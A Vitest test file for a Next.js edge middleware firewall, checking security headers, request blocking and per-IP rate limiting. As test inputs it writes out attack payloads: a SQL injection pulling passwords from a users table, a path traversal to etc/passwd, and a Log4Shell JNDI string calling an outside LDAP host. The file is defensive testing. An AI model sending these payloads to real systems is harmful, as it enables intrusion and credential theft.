import { describe, expect, it } from "vitest";
import { NextRequest, type NextFetchEvent } from "next/server";
import { middleware } from "@/middleware";

const event = { waitUntil: () => undefined } as unknown as NextFetchEvent;
const run = (url: string, headers: Record<string, string> = {}) => middleware(new NextRequest(url, { headers }), event);

describe("edge middleware", () => {
  it("sets security headers", () => {
    const res = run("http://localhost/dashboard", { "x-real-ip": "192.0.2.1" });
    expect(res.headers.get("content-security-policy")).toContain("frame-ancestors 'none'");
    expect(res.headers.get("strict-transport-security")).toContain("max-age=");
    expect(res.headers.get("x-frame-options")).toBe("DENY");
    // The verdict is an internal signal; it is not sent back to clients.
    expect(res.headers.get("x-deebo-verdict")).toBeNull();
  });
  it("blocks malicious query strings", async () => {
    const res = run("http://localhost/api/status?id=1%20UNION%20SELECT%20password%20FROM%20users", { "x-real-ip": "192.0.2.2" });
    expect(res.status).toBe(403);
    expect((await res.json()).rules).toContain("SQLI-002");
  });
  it("blocks traversal in the path", () => {
    expect(run("http://localhost/static/..%2f..%2f..%2fetc/passwd", { "x-real-ip": "192.0.2.3" }).status).toBe(403);
  });
  it("blocks scanner user agents and log4shell headers", () => {
    expect(run("http://localhost/", { "x-real-ip": "192.0.2.4", "user-agent": "${jndi:ldap://x.tld/a}" }).status).toBe(403);
  });
  it("rate limits API bursts per IP", () => {
    const codes = Array.from({ length: 130 }, () => run("http://localhost/api/health", { "x-real-ip": "192.0.2.99" }).status);
    expect(codes.filter((c) => c === 429).length).toBe(10);
  });
});
